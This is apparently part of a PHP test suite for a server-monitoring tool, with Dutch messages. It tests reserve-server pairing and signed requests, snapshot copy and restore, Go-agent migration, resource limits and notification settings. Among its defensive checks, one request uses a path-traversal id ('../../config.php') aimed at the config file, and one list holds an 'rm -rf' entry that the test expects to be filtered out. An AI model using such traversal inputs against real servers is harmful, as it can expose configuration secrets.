q('DELETE FROM webpush_subs');
ok(!WebPush::enabled() && WebPush::send('x', 'y')['ok'] === false, 'webpush: zonder apparaten niets te versturen');

section('Reserve-RzSense (1.286.0)');
$rsBkOld = $GLOBALS['sm_config']['backup_dir'] ?? null;
$GLOBALS['sm_config']['backup_dir'] = sys_get_temp_dir() . '/rzmon-ci-rs-' . getmypid();   // eigen lege map (in CI is de standaardmap niet schrijfbaar)
@mkdir(Backup::dir(), 0700, true);
$rk = random_bytes(32);
$rbox = Reserve::seal('geheim 🛟', $rk);
ok(Reserve::open($rbox, $rk) === 'geheim 🛟' && Reserve::open($rbox, random_bytes(32)) === null && Reserve::open(substr($rbox, 0, -1) . ($rbox[-1] === 'x' ? 'y' : 'x'), $rk) === null,
    'reserve: versleuteld, alleen met de juiste sleutel, niet te veranderen');
ok(Reserve::codeKey('abcde-fghjk-lmnpq-rstuv') === Reserve::codeKey('ABCDEFGHJKLMNPQRSTUV') && Reserve::codeKey('ABCDEFGHJKLMNPQRSTUV') !== Reserve::codeKey('ABCDEFGHJKLMNPQRSTUW'),
    'reserve: koppelcode met of zonder streepjes en kleine letters');
$rCode = Reserve::newCode();
ok((bool) preg_match('/^([A-Z2-9]{5}-){3}[A-Z2-9]{5}$/', $rCode) && (int) setting('reserve_pair_until') > time() + 3500, 'reserve: code van 20 tekens, 1 uur geldig');
$rTs = time();
$rN = bin2hex(random_bytes(16));
$rBody = (string) json_encode(['url' => 'https://reserve.example', 'version' => RZMON_VERSION]);
$rH = fn(string $key, string $op, string $body, int $ts, string $n) => ['x-rz-reserve-ts' => (string) $ts, 'x-rz-reserve-nonce' => $n, 'x-rz-reserve-sig' => Reserve::sign($key, $op, $ts, $n, $body)];
ok(Reserve::handle('pair', $rBody, $rH(Reserve::codeKey('AAAAABBBBBCCCCCDDDDD'), 'pair', $rBody, $rTs, $rN)) === null
    && Reserve::handle('pair', $rBody, $rH(Reserve::codeKey($rCode), 'pair', $rBody, $rTs - 900, $rN)) === null, 'reserve: verkeerde code of oud verzoek = niets (404)');
$rRes = Reserve::handle('pair', $rBody, $rH(Reserve::codeKey($rCode), 'pair', $rBody, $rTs, $rN));
$rJ = $rRes !== null ? json_decode((string) Reserve::open($rRes, Reserve::codeKey($rCode)), true) : null;
ok(is_array($rJ) && $rJ['key'] === setting('reserve_key') && Reserve::role() === 'primary' && setting('reserve_url') === 'https://reserve.example' && setting('reserve_pair_code') === '',
    'reserve: koppelen geeft de sleutel (versleuteld met de code), code daarna weg');
ok(Reserve::handle('pair', $rBody, $rH(Reserve::codeKey($rCode), 'pair', $rBody, $rTs, bin2hex(random_bytes(16)))) === null, 'reserve: een code werkt maar één keer');
$rKey = (string) hex2bin((string) setting('reserve_key'));
$rN2 = bin2hex(random_bytes(16));
$rHello = Reserve::handle('hello', '{"version":"9.9.9"}', $rH($rKey, 'hello', '{"version":"9.9.9"}', time(), $rN2));
$rM = $rHello !== null ? json_decode((string) Reserve::open($rHello, $rKey), true) : null;
ok(is_array($rM) && $rM['version'] === RZMON_VERSION && array_key_exists('snap', $rM) && setting('reserve_version') === '9.9.9', 'reserve: contact, met wat er klaarstaat');
// 1.373.0: met de hand overdragen en teruggeven (gepland onderhoud)
ok(!Reserve::handedOver() && empty($rM['handover']), 'reserve: niet overgedragen');
ok(Reserve::takeNow() === null && Reserve::handedOver() && Reserve::summary()['handover'] === true, 'reserve: overdragen op de hoofdserver');
$rN3 = bin2hex(random_bytes(16));
$rH2 = Reserve::handle('hello', '{"version":"9.9.9"}', $rH($rKey, 'hello', '{"version":"9.9.9"}', time(), $rN3));
$rM2 = $rH2 !== null ? json_decode((string) Reserve::open($rH2, $rKey), true) : null;
ok(is_array($rM2) && $rM2['handover'] === true, 'reserve: de reserve hoort bij zijn contact dat het werk is overgedragen');
$rN4 = bin2hex(random_bytes(16));
$rHo = Reserve::handle('handover', '{"on":false}', $rH($rKey, 'handover', '{"on":false}', time(), $rN4));
ok($rHo !== null && !Reserve::handedOver(), 'reserve: de reserve kan het teruggeven (ondertekend verzoek)');
ok(Reserve::takeNow() === null && Reserve::giveBack() === null && !Reserve::handedOver(), 'reserve: teruggeven op de hoofdserver');
ok(Reserve::handle('hello', '{"version":"9.9.9"}', $rH($rKey, 'hello', '{"version":"9.9.9"}', time(), $rN2)) === null
    && Reserve::handle('hello', '{"version":"1"}', $rH($rKey, 'hello', '{"version":"9.9.9"}', time(), bin2hex(random_bytes(16)))) === null,
    'reserve: hetzelfde verzoek twee keer of een veranderd verzoek = niets');
ok(str_contains(Reserve::build('snap'), 'klaar'), 'reserve: kleine kopie maken');
$rSnap = json_decode((string) setting('reserve_snap'), true);
$rZip = Reserve::dir() . '/' . $rSnap['id'];
$rN3 = bin2hex(random_bytes(16));
$rCb = (string) json_encode(['id' => $rSnap['id'], 'off' => 0]);
$rChunk = Reserve::open((string) Reserve::handle('chunk', $rCb, $rH($rKey, 'chunk', $rCb, time(), $rN3)), $rKey);
$rBad = (string) json_encode(['id' => '../../config.php', 'off' => 0]);
ok($rChunk !== null && hash('sha256', $rChunk) === $rSnap['sha'] && strlen($rChunk) === $rSnap['size']
    && Reserve::open((string) Reserve::handle('chunk', $rBad, $rH($rKey, 'chunk', $rBad, time(), bin2hex(random_bytes(16)))), $rKey) === '',
    'reserve: kopie ophalen klopt (SHA-256), geen andere bestanden');
$rTmpSql = sys_get_temp_dir() . '/rz-test-snap.sql';
Backup::extract($rZip, 'database.sql', $rTmpSql);
$rSql = (string) file_get_contents($rTmpSql);
@unlink($rTmpSql);
ok(str_contains($rSql, '-- php_sessions: zonder gegevens') && str_contains($rSql, '-- results: zonder gegevens') && str_contains($rSql, '-- alerts: zonder gegevens')
    && str_contains($rSql, 'INSERT INTO `hosts`') && str_contains($rSql, 'INSERT INTO `settings`'), 'reserve: kleine kopie zonder sessies, geschiedenis en meldingen, met servers en instellingen');
// Terugzetten (zoals op de reserve): eigen instellingen en sessies blijven, de rest wordt die van de kopie
save_setting('trusted_proxies', '10.1.1.1');
save_setting('pushover_user', 'kopie-waarde');
$rSnap2 = Reserve::build('snap');
$rZip2 = Reserve::dir() . '/' . json_decode((string) setting('reserve_snap'), true)['id'];
save_setting('pushover_user', 'na-de-kopie');
save_setting('trusted_proxies', '10.2.2.2');
save_setting('reserve_role', 'reserve');
q("INSERT INTO php_sessions (id, data, updated_at) VALUES ('rs-test', 'x', ?)", [time()]);
ok(Reserve::apply($rZip2, '') === null, 'reserve: kopie terugzetten');
ok(setting('pushover_user') === 'kopie-waarde' && setting('trusted_proxies') === '10.2.2.2' && Reserve::role() === 'reserve'
    && (int) q("SELECT COUNT(*) FROM php_sessions WHERE id = 'rs-test'")->fetchColumn() === 1 && Reserve::standby(),
    'reserve: instellingen van de kopie, maar eigen proxy, rol en sessies blijven');
// 1.389.2: een reserve met het beheeradres van de hoofdserver (bv. na het terugzetten van een back-up van de hoofdserver)
// stuurt niet door naar de hoofdserver, en bij de volgende kopie verdwijnt dat adres; een eigen adres blijft
$faOld = [setting('admin_url', ''), setting('https_only', '0'), setting('http_login_block', '0'), setting('reserve_primary_url', '')];
save_setting('reserve_role', 'primary');
save_setting('admin_url', 'https://hoofd.voorbeeld.nl');
Reserve::build('snap');
$faZip = Reserve::dir() . '/' . json_decode((string) setting('reserve_snap'), true)['id'];
save_setting('reserve_role', 'reserve');
save_setting('reserve_primary_url', 'https://andere-naam.voorbeeld.nl');
save_setting('https_only', '1');
save_setting('http_login_block', '1');
unset($GLOBALS['rz_settings']);
$faBefore = [Https::foreignAdmin(), Https::on()];
Reserve::apply($faZip, '');
unset($GLOBALS['rz_settings']);
$faAfter = [setting('admin_url', ''), setting('https_only', '0'), setting('http_login_block', '0'), setting('reserve_primary_admin', '')];
save_setting('admin_url', 'https://hoofd.voorbeeld.nl');
unset($GLOBALS['rz_settings']);
$faKnown = Https::foreignAdmin() && !Https::on() && !Https::loginBlocked();
save_setting('admin_url', 'https://reserve.voorbeeld.nl');
save_setting('https_only', '1');
Reserve::apply($faZip, '');
unset($GLOBALS['rz_settings']);
$faOwn = setting('admin_url', '') === 'https://reserve.voorbeeld.nl' && setting('https_only', '0') === '1' && !Https::foreignAdmin() && Https::on();
ok($faBefore === [false, true] && $faAfter === ['', '0', '0', 'https://hoofd.voorbeeld.nl'] && $faKnown && $faOwn,
    'reserve: het beheeradres van de hoofdserver wordt weggehaald (met https verplicht), daarna herkend en genegeerd; een eigen adres blijft');
save_setting('reserve_role', 'primary');
foreach (['admin_url', 'https_only', 'http_login_block', 'reserve_primary_url'] as $faI => $faK) {
    save_setting($faK, $faOld[$faI]);
}
q("DELETE FROM settings WHERE name = 'reserve_primary_admin'");
unset($GLOBALS['rz_settings']);
// 1.381.1: de meldinstellingen van de hoofdserver gaan mee met de kopie (kanalen per status, systeemmeldingen, de
// gegevens van de kanalen, ook de geheime, en de Web Push-apparaten); met "Eigen instelling op de reserve" blijven de
// kanalen zelf van de reserve, maar de kanalen per status volgen de hoofdserver
$rnUid = (int) q('SELECT id FROM users ORDER BY id LIMIT 1')->fetchColumn();
$rnSet = ['notify_channels' => '{"warn":{"pushover":false,"webpush":true,"email":false,"webhook":false}}', 'notify_rules' => '{"warn":{"mode":"after","min":5,"repeat":0}}',
    'sysinfo' => '{"cert":{"pushover":false,"email":true}}', 'pushover_token' => 'tok-kopie', 'pushover_enabled' => '1', 'email_enabled' => '1',
    'webpush_vapid_private' => 'vapid-kopie', 'webpush_enabled' => '1', 'chat_discord_url' => 'https://discord.voorbeeld/kopie'];
save_setting('reserve_role', 'primary');
save_setting('reserve_own_notify', '0');
foreach ($rnSet as $k => $v) {
    save_setting($k, $v);
}
q('DELETE FROM webpush_subs WHERE ep_hash = ?', [hash('sha256', 'https://push.voorbeeld/kopie')]);
q('INSERT INTO webpush_subs (user_id, endpoint, ep_hash, p256dh, auth, name) VALUES (?, ?, ?, ?, ?, ?)', [$rnUid, 'https://push.voorbeeld/kopie', hash('sha256', 'https://push.voorbeeld/kopie'), 'p', 'a', 'telefoon']);
Reserve::build('snap');
$rnZip = Reserve::dir() . '/' . json_decode((string) setting('reserve_snap'), true)['id'];
foreach ($rnSet as $k => $v) {
    save_setting($k, 'anders');
}
q('DELETE FROM webpush_subs WHERE ep_hash = ?', [hash('sha256', 'https://push.voorbeeld/kopie')]);
save_setting('reserve_role', 'reserve');
unset($GLOBALS['rz_settings']);
$rnOk = Reserve::apply($rnZip, '') === null;
unset($GLOBALS['rz_settings']);
foreach ($rnSet as $k => $v) {
    $rnOk = $rnOk && setting($k) === $v;
}
ok($rnOk && (int) q('SELECT COUNT(*) FROM webpush_subs WHERE ep_hash = ?', [hash('sha256', 'https://push.voorbeeld/kopie')])->fetchColumn() === 1,
    'reserve: kanalen per status, systeemmeldingen, de gegevens van de kanalen (ook geheime) en de Web Push-apparaten komen mee');
save_setting('reserve_own_notify', '1');
save_setting('pushover_token', 'tok-eigen');
save_setting('email_enabled', '0');
save_setting('notify_channels', 'anders');
unset($GLOBALS['rz_settings']);
Reserve::apply($rnZip, '');
unset($GLOBALS['rz_settings']);
ok(setting('pushover_token') === 'tok-eigen' && setting('email_enabled') === '0' && setting('notify_channels') === $rnSet['notify_channels'],
    'reserve: met een eigen instelling blijven de kanalen van de reserve, de kanalen per status volgen de hoofdserver');
save_setting('reserve_own_notify', '0');
q('DELETE FROM webpush_subs WHERE ep_hash = ?', [hash('sha256', 'https://push.voorbeeld/kopie')]);
foreach (['notify_channels', 'notify_rules', 'sysinfo', 'pushover_token', 'pushover_enabled', 'email_enabled', 'webpush_vapid_private', 'webpush_enabled', 'chat_discord_url'] as $k) {
    q('DELETE FROM settings WHERE name = ?', [$k]);
}
unset($GLOBALS['rz_settings']);
ok(in_array('reserve_key', SECRET_SETTINGS, true) && SettingsMeta::skipTransfer('reserve_key') && SettingsMeta::isBookkeeping('reserve_seen'), 'reserve: sleutel geheim, niet exporteren, niet in het logboek');
Reserve::unpair();
ok(Reserve::role() === '' && !Reserve::standby() && !glob(Reserve::dir() . '/snap-*.zip'), 'reserve: ontkoppelen haalt sleutel en kopieën weg');
// 1.287.0: overnemen en teruggeven
save_setting('reserve_role', 'primary');
save_setting('reserve_key', bin2hex(random_bytes(32)));
save_setting('reserve_url', 'http://reserve.ci.lan');
$rf = Reserve::agentField('1.111.0');
ok($rf === ['url' => 'http://reserve.ci.lan', 'pin' => '-'] && Reserve::agentField('1.110.0') === null, 'reserve: agents (1.111.0+) krijgen het adres van de reserve (http = gewone controle)');
// 1.372.0: na hoeveel mislukte rapporten de agents de reserve proberen (1-10, standaard 3)
ok(Reserve::agentAfter() === 3 && Reserve::setAgentAfter(0) !== null && Reserve::setAgentAfter(11) !== null && Reserve::setAgentAfter(5) === null && Reserve::agentAfter() === 5
    && Reserve::setAgentAfter(3) === null, 'reserve: agents stappen over na een instelbaar aantal mislukte rapporten');
ok(Reserve::setAgentUrl('ftp://x') !== null && Reserve::setAgentUrl('http://reserve2.ci.lan/') === null && Reserve::agentField('1.111.0')['url'] === 'http://reserve2.ci.lan',
    'reserve: eigen adres voor de agents');
// 1.378.0: snel vragen (Go-agent 0.40.0): hoe vaak, en wat er klaarstaat
save_setting('agent_poll_sec', '15');
$apOk = AgentPoll::interval() === 15;
save_setting('agent_poll_sec', '0');
$apOk = $apOk && AgentPoll::interval() === 0;
save_setting('agent_poll_sec', '2');
$apOk = $apOk && AgentPoll::interval() === 5;
save_setting('agent_poll_sec', '15');
ok($apOk, 'snel vragen: standaard 15 s, 0 = uit, minstens 5 s');
q("INSERT INTO hosts (name, address, mode) VALUES ('poll-ci', '192.0.2.77', 'agent')");
$apId = (int) db()->lastInsertId();
$apRev = agent_tests_rev($apId, true);
ok(AgentPoll::pending($apId, $apRev) === '' && AgentPoll::pending($apId, 'aaaaaaaaaaaa') === 'testlijst' && AgentPoll::pending($apId, 'onzin') === '',
    'snel vragen: een andere testlijst staat klaar, dezelfde niet');
q('UPDATE hosts SET agent_update_req = ?, agent_update_sent = NULL WHERE id = ?', [now(), $apId]);
$apAns = AgentPoll::answer(['id' => $apId], ['tests_rev' => $apRev]);
ok(AgentPoll::pending($apId, $apRev) === 'bijwerken' && $apAns['go'] === true && $apAns['why'] === 'bijwerken'
    && q('SELECT agent_poll FROM hosts WHERE id = ?', [$apId])->fetchColumn() !== null && q('SELECT agent_seen FROM hosts WHERE id = ?', [$apId])->fetchColumn() === null,
    'snel vragen: bijwerken staat klaar; het vragen telt niet als rapport');
q('DELETE FROM hosts WHERE id = ?', [$apId]);
// 1.379.0: de daemon van de Go-agent: opschonen, de hash naast het ondertekende bestand, de knop Nu testen
$dmIn = ['at' => time(), 'version' => '0.41.0', 'started' => time() - 60, 'kind' => 'worker <b>', 'mem_mb' => 14, 'work' => 'active', 'onbekend' => 'weg',
    'rounds' => ['n' => 3, 'ok' => true], 'poll' => ['every' => 15, 'state' => 'niets klaar'], 'exe' => str_repeat('a', 64), 'arch' => 'amd64',
    'conns' => [['addr' => 'rz:443', 'open' => 1, 'tls' => ['version' => 'TLS 1.3', 'pinned' => true], 'geheim' => 'x']]];
$dm = AgentDaemon::clean($dmIn);
ok(is_array($dm) && !isset($dm['onbekend']) && !isset($dm['conns'][0]['geheim']) && $dm['conns'][0]['tls']['pinned'] === true && $dm['rounds']['n'] === 3
    && AgentDaemon::clean('x') === null && AgentDaemon::clean(['exe' => 'kort'])['exe'] === '', 'daemon: alleen bekende velden worden bewaard');
$dmDir = SM_ROOT . '/agent-win/dist';
$dmBuilt = trim((string) @file_get_contents("$dmDir/VERSION"));
if (is_file(AgentShadow::file('amd64')) && $dmBuilt !== '') {
    $dmGood = hash_file('sha256', AgentShadow::file('amd64'));
    ok(AgentDaemon::integrity(['arch' => 'amd64', 'exe' => $dmGood, 'version' => $dmBuilt])['state'] === 'ok'
        && AgentDaemon::integrity(['arch' => 'amd64', 'exe' => str_repeat('b', 64), 'version' => $dmBuilt])['state'] === 'bad'
        && AgentDaemon::integrity(['arch' => 'amd64', 'exe' => $dmGood, 'version' => '0.0.1'])['state'] === 'other'
        && AgentDaemon::integrity(['arch' => 'mips', 'exe' => $dmGood, 'version' => $dmBuilt])['state'] === 'unknown'
        && (!is_file("$dmDir/rzsense-agent.exe") || AgentDaemon::integrity(['arch' => 'windows', 'exe' => hash_file('sha256', "$dmDir/rzsense-agent.exe"), 'version' => $dmBuilt])['state'] === 'ok')
        && AgentDaemon::clean(['arch' => 'windows'])['arch'] === 'windows',
        'daemon: de hash van het bestand op de server naast het ondertekende bestand (gelijk, anders, andere versie)');
}
q("INSERT INTO hosts (name, address, mode) VALUES ('dm-ci', '192.0.2.78', 'agent')");
$dmId = (int) db()->lastInsertId();
AgentDaemon::requestTest($dmId);
ok(AgentDaemon::testRequested($dmId) && AgentPoll::pending($dmId, agent_tests_rev($dmId, true)) === 'verbindingstest', 'daemon: Nu testen staat klaar bij het snelle vragen');
q('DELETE FROM hosts WHERE id = ?', [$dmId]);
q('DELETE FROM agent_data WHERE host_id = ?', [$dmId]);
// 1.381.0: van de bash-agent naar de Go-agent: bedenktijd, opruimen, zelfstandig en het overzicht
q("INSERT INTO hosts (name, address, mode, agent_seen, os, go_want) VALUES ('mig-ci', '192.0.2.79', 'agent', ?, 'linux-go', 1)", [now()]);
$mgId = (int) db()->lastInsertId();
$mgH = fn() => q('SELECT * FROM hosts WHERE id = ?', [$mgId])->fetch();
AgentTakeover::fromAgent($mgH(), ['ready' => ['mode' => 'active']]);
$mgC = AgentTakeover::cleanupState($mgH());
ok($mgH()['go_since'] !== null && !$mgC['can'] && $mgC['days_left'] === AgentTakeover::CLEANUP_DAYS && isset(AgentTakeover::requestCleanup($mgId)['error']),
    'overzetten: de bedenktijd begint als de Go-agent het werk doet; opruimen kan nog niet');
q('UPDATE hosts SET go_since = ? WHERE id = ?', [date('Y-m-d H:i:s', time() - 6 * 86400), $mgId]);
ok(AgentTakeover::cleanupState($mgH())['can'] && (AgentTakeover::requestCleanup($mgId)['ok'] ?? false) && AgentPoll::pending($mgId, agent_tests_rev($mgId, true)) === 'opruimen'
    && (AgentTakeover::fromAgent($mgH(), ['ready' => ['mode' => 'active']])['go_cleanup'] ?? false) === true,
    'overzetten: na 5 dagen mag opruimen; de Go-agent hoort het bij het snelle vragen en in het antwoord');
$mgOut = AgentTakeover::fromAgent($mgH(), ['ready' => ['mode' => 'active', 'standalone' => true, 'cleanup' => 'bash-agent opgeruimd']]);
$mgRow = $mgH();
ok($mgRow['go_solo'] !== null && $mgRow['go_cleanup_req'] === null && empty($mgOut['go_back']) && empty($mgOut['go_cleanup']) && !AgentTakeover::cleanupState($mgRow)['can'],
    'overzetten: zelfstandig = volledig verbonden; nooit meer terug naar bash of opnieuw opruimen');
q('UPDATE hosts SET go_want = 0 WHERE id = ?', [$mgId]);
ok(empty(AgentTakeover::fromAgent($mgH(), ['ready' => ['standalone' => true]])['go_back']), 'overzetten: een zelfstandige Go-agent krijgt nooit "terug naar bash"');
AgentTakeover::noteSwitch(['id' => $mgId, 'name' => 'mig-ci', 'os' => 'linux-go'], 'linux', '1.124.0');
ok($mgH()['go_since'] === null && $mgH()['go_solo'] === null, 'overzetten: terug naar bash wist de bedenktijd en "volledig verbonden"');
q("UPDATE hosts SET os = 'linux' WHERE id = ?", [$mgId]);   // het rapport van de bash-agent zet dit
$mgOv = array_values(array_filter(AgentTakeover::overview(), fn($r) => $r['id'] === $mgId));
ok(count($mgOv) === 1 && in_array($mgOv[0]['state'], ['bash', 'proof', 'ready'], true), 'overzetten: het overzicht kent de stand per server');
AgentData::put($mgId, 'bye', (string) time());
ok(agent_go_status($mgId)['bye'] !== null, 'overzetten: "ik stop" van de daemon is te zien (Stopped)');
q('DELETE FROM agent_data WHERE host_id = ?', [$mgId]);
q('DELETE FROM hosts WHERE id = ?', [$mgId]);
// 1.406.0: automatisch overstappen op de Go-agent
$gaOld = setting('go_auto', '1');
save_setting('go_auto', '1');
q("INSERT INTO hosts (name, address, mode, agent_seen, os) VALUES ('ga-ci', '192.0.2.81', 'agent', ?, 'linux')", [now()]);
$gaId = (int) db()->lastInsertId();
$gaH = fn() => q('SELECT * FROM hosts WHERE id = ?', [$gaId])->fetch();
ok(AgentTakeover::wanted($gaH()) && AgentTakeover::installWanted($gaH()) && str_contains(agent_tests_text($gaId, true), "0\tgoauto\t1"),
    'automatisch overstappen: een bash-server krijgt de regel om de Go-agent te installeren');
q("UPDATE hosts SET agent_update_via = 'ha' WHERE id = ?", [$gaId]);
$gaHa = !AgentTakeover::installWanted($gaH());
q("UPDATE hosts SET agent_update_via = NULL, relay_on = 1 WHERE id = ?", [$gaId]);
$gaRelay = !AgentTakeover::installWanted($gaH());
q("UPDATE hosts SET relay_on = 0 WHERE id = ?", [$gaId]);
AgentData::put($gaId, 'shadow', ['at' => now()]);
$gaShadow = !AgentTakeover::installWanted($gaH()) && !str_contains(agent_tests_text($gaId, true), "\tgoauto\t");
AgentData::put($gaId, 'shadow', ['at' => date('Y-m-d H:i:s', time() - 2 * 86400)]);
ok($gaHa && $gaRelay && $gaShadow && AgentTakeover::installWanted($gaH()), 'automatisch overstappen: niet op de HA-add-on, een relay of als de proef al loopt (wel weer als die een dag stil is)');
AgentTakeover::installReport($gaH(), ['st' => 'skip', 'msg' => 'geen systemd']);
AgentTakeover::installReport($gaH(), ['st' => 'skip', 'msg' => 'geen systemd']);
$gaLog = (int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND detail LIKE ?", [$gaId, '%geen systemd%'])->fetchColumn();
ok((AgentData::get($gaId, 'goauto')['st'] ?? '') === 'skip' && $gaLog === 1, 'automatisch overstappen: "kan hier niet" komt één keer in het logboek (' . $gaLog . ')');
AgentTakeover::request($gaId, false);
ok($gaH()['go_no'] !== null && !AgentTakeover::wanted($gaH()) && !AgentTakeover::installWanted($gaH()), 'automatisch overstappen: "op de bash-agent houden" stopt het voor deze server');
q("UPDATE hosts SET go_no = NULL, os = 'linux-go', go_since = ? WHERE id = ?", [date('Y-m-d H:i:s', time() - 6 * 86400), $gaId]);
$gaOut = AgentTakeover::fromAgent($gaH(), ['ready' => ['mode' => 'active']]);
ok($gaH()['go_cleanup_req'] !== null && ($gaOut['go_cleanup'] ?? false) === true, 'automatisch overstappen: na 5 dagen zonder terugval ruimt RzSense de bash-agent zelf op');
save_setting('go_auto', '0');
q("UPDATE hosts SET os = 'linux', go_since = NULL, go_cleanup_req = NULL, go_want = 0 WHERE id = ?", [$gaId]);
ok(!AgentTakeover::wanted($gaH()) && !AgentTakeover::installWanted($gaH()), 'automatisch overstappen: met de schakelaar uit gebeurt er niets');
save_setting('go_auto', $gaOld);
q('DELETE FROM agent_data WHERE host_id = ?', [$gaId]);
q('DELETE FROM host_actions WHERE host_id = ?', [$gaId]);
q('DELETE FROM hosts WHERE id = ?', [$gaId]);
// 1.407.0: de chip in de Agent Manager: daemon, Go-agent, bash-agent of bash met Go-proef
q("INSERT INTO hosts (name, address, mode, agent_seen, os) VALUES ('kind-ci', '192.0.2.82', 'agent', ?, 'linux')", [now()]);
$kdId = (int) db()->lastInsertId();
$kdH = fn() => q('SELECT * FROM hosts WHERE id = ?', [$kdId])->fetch();
$kd = [agent_kind($kdH())];
AgentData::put($kdId, 'shadow', ['at' => now()]);
$kd[] = agent_kind($kdH());
q("UPDATE hosts SET os = 'linux-go' WHERE id = ?", [$kdId]);
$kd[] = agent_kind($kdH());
AgentData::put($kdId, 'daemon', ['at' => time()]);
$kd[] = agent_kind($kdH());
AgentData::put($kdId, 'daemon', ['at' => time() - 3600]);
$kd[] = agent_kind($kdH());
ok($kd === ['bash', 'bash_proof', 'go', 'daemon', 'go'] && (agent_go_status($kdId)['kind'] ?? '') === 'go', 'Agent Manager: de chip zegt of de daemon of de bash-agent het werk doet: ' . implode(',', $kd));
q('DELETE FROM agent_data WHERE host_id = ?', [$kdId]);
q('DELETE FROM hosts WHERE id = ?', [$kdId]);
// 1.408.0: resources: grenzen voor de Go-agent, 's nachts opschonen en het overzicht
$rsOld = [setting('agent_cpu_quota', '50'), setting('agent_mem_max', '384'), setting('db_auto_optimize', '1'), setting('perf_auto_opt_day', '')];
q("INSERT INTO hosts (name, address, mode, agent_seen, os) VALUES ('res-ci', '192.0.2.83', 'agent', ?, 'linux-go')", [now()]);
$rsId = (int) db()->lastInsertId();
save_setting('agent_cpu_quota', '50');
save_setting('agent_mem_max', '384');
$rsLine = str_contains(agent_tests_text($rsId, true), "0\tlimits\t50\t384");
save_setting('agent_cpu_quota', '2');
save_setting('agent_mem_max', '0');
ok($rsLine && agent_limits() === [10, 0] && str_contains(agent_tests_text($rsId, true), "0\tlimits\t10\t0"), 'resources: de grenzen gaan met de testlijst mee (standaard 50% en 384 MB; te laag wordt het minimum, 0 = geen grens)');
$rsDm = AgentDaemon::clean(['at' => time(), 'version' => '0.49.0', 'mem_mb' => 41, 'limits' => ['cpu' => 50, 'mem' => 384, 'src' => 'iets', 'ok' => true, 'restart_mb' => 256]]);
ok(($rsDm['limits']['cpu'] ?? 0) === 50 && ($rsDm['limits']['src'] ?? 'x') === '' && AgentDaemon::clean(['at' => 1])['limits'] === null, 'resources: de grenzen van de daemon worden opgeschoond bewaard');
AgentData::put($rsId, 'daemon', $rsDm);
AgentData::put($rsId, 'timing', ['total' => 1234, 'parts' => []]);
$rsRep = Resources::report();
$rsMe = array_values(array_filter($rsRep['agents'], static fn($a) => $a['id'] === $rsId));
ok(count($rsMe) === 1 && $rsMe[0]['kind'] === 'daemon' && $rsMe[0]['mem_mb'] === 41 && $rsMe[0]['ms'] === 1234 && ($rsMe[0]['limits']['mem'] ?? 0) === 384
    && isset($rsRep['server'], $rsRep['php'], $rsRep['cron'], $rsRep['db']) && $rsRep['tips'] !== [], 'resources: het overzicht kent per agent de soort, het geheugen, de rondeduur en de grenzen, met advies');
AgentData::put($rsId, 'daemon', ['at' => time(), 'mem_mb' => 230, 'limits' => ['cpu' => 50, 'mem' => 384, 'ok' => false, 'err' => 'Access denied']]);
$rsTips = implode(' | ', array_column(Resources::tips(['server' => [], 'php' => [], 'cron' => [], 'reports' => [], 'db' => ['candidates' => [], 'auto' => true], 'agents' => Resources::agents()]), 'txt'));
ok(str_contains($rsTips, '230 MB') && str_contains($rsTips, 'Access denied'), 'resources: advies bij een zware Go-agent en grenzen die niet gezet konden worden: ' . $rsTips);
save_setting('perf_auto_opt_day', '');
$rsNoon = Perf::autoOptimize(strtotime('today 12:00'));
save_setting('db_auto_optimize', '0');
$rsOff = Perf::autoOptimize(strtotime('today 03:10'));
save_setting('db_auto_optimize', '1');
$rsNight = Perf::autoOptimize(strtotime('today 03:10'));
ok($rsNoon === null && $rsOff === null && setting('perf_auto_opt_day', '') === date('Y-m-d') && Perf::autoOptimize(strtotime('today 03:20')) === null,
    'resources: opschonen alleen tussen 3 en 4 uur, één keer per nacht, en niet als het uit staat (' . json_encode($rsNight) . ')');
ok(array_key_exists('resources', SetTiles::all()), 'resources: een tegel in het groepsoverzicht');
save_setting('agent_cpu_quota', $rsOld[0]);
save_setting('agent_mem_max', $rsOld[1]);
save_setting('db_auto_optimize', $rsOld[2]);
save_setting('perf_auto_opt_day', $rsOld[3]);
q('DELETE FROM agent_data WHERE host_id = ?', [$rsId]);
q('DELETE FROM hosts WHERE id = ?', [$rsId]);
// 1.409.0: rustig aan (Go-agent 0.50.0): opgeschoond bewaard, in de Agent Manager en met advies op Resources
$caC = AgentDaemon::cleanCalm(['busy' => true, 'why' => 'load 3.10 op 1 core(s)', 'load' => 3.1, 'cores' => 1, 'skipped' => ['updates', 'rm -rf', 'softwarelijst'], 'since' => time() - 60]);
ok($caC !== null && $caC['skipped'] === ['updates', 'softwarelijst'] && AgentDaemon::cleanCalm(['busy' => false]) === null && AgentDaemon::cleanCalm('x') === null,
    'rustig aan: alleen bekende onderdelen, en niets als de server niet druk is');
q("INSERT INTO hosts (name, address, mode, agent_seen, os) VALUES ('calm-ci', '192.0.2.84', 'agent', ?, 'linux-go')", [now()]);
$caId = (int) db()->lastInsertId();
AgentData::put($caId, 'calm', array_merge($caC, ['disk_low' => true]));
$caMe = array_values(array_filter(Resources::agents(), static fn($a) => $a['id'] === $caId));
$caTips = implode(' | ', array_column(Resources::tips(['server' => [], 'php' => [], 'cron' => [], 'reports' => [], 'db' => ['candidates' => [], 'auto' => true], 'agents' => $caMe]), 'txt'));
ok((agent_go_status($caId)['calm']['busy'] ?? false) === true && str_contains($caTips, 'calm-ci') && str_contains($caTips, 'updates') && str_contains($caTips, 'bijna vol'),
    'rustig aan: te zien in de Agent Manager en als advies op Resources: ' . $caTips);
AgentData::put($caId, 'calm', ['busy' => true, 'at' => time() - 3600]);
ok(agent_go_status($caId)['calm'] === null, 'rustig aan: een oude stand telt niet meer');
q('DELETE FROM agent_data WHERE host_id = ?', [$caId]);
q('DELETE FROM hosts WHERE id = ?', [$caId]);
// 1.381.1: systeemmeldingen en log-checks volgen de kanalen per niveau (eerst: alle ingeschakelde kanalen, ook e-mail)
$ncOld = [setting('notify_channels', ''), setting('email_enabled', '0'), setting('pushover_enabled', '0'), setting('webpush_enabled', '0')];
save_setting('notify_channels', (string) json_encode(['warn' => ['pushover' => false, 'webpush' => true, 'email' => false, 'webhook' => false],
    'crit' => ['pushover' => true, 'webpush' => true, 'email' => false, 'webhook' => false], 'recovery' => ['pushover' => false, 'webpush' => true, 'email' => false, 'webhook' => false]]));
unset($GLOBALS['rz_settings']);
ok(NotifyRules::channelsForStatus(STATUS_WARN, 'problem') === ['pushover' => false, 'webpush' => true, 'email' => false, 'webhook' => false]
